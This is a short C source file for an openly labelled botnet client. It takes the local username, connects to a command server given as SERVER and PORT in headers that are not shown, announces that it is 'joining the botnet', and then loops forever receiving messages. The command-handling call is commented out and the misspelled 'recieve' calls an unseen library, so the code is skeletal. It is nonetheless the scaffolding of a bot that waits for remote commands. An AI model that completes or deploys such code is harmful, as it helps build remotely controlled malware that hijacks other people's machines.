#include "lib/utils.h"
#include "lib/macros.h"
#include "lib/connect.h"

int main(void) {
	// Get the client's username and store it in name
	char* name = getenv("USER");
	int channel = init_channel(SERVER, PORT, name);
	if (channel < 0) {
		fprintf(stderr, "Failed to connect to server.\n");
		return 1;
	}
	char msg[CMD_LENGTH];
	printf("%s joining the botnet\n", name);

	while (1) {
		recieve(channel, msg);
		// parse(channel, msg, name); // Adjust if your parse takes only two arguments
	}
	return 0;
}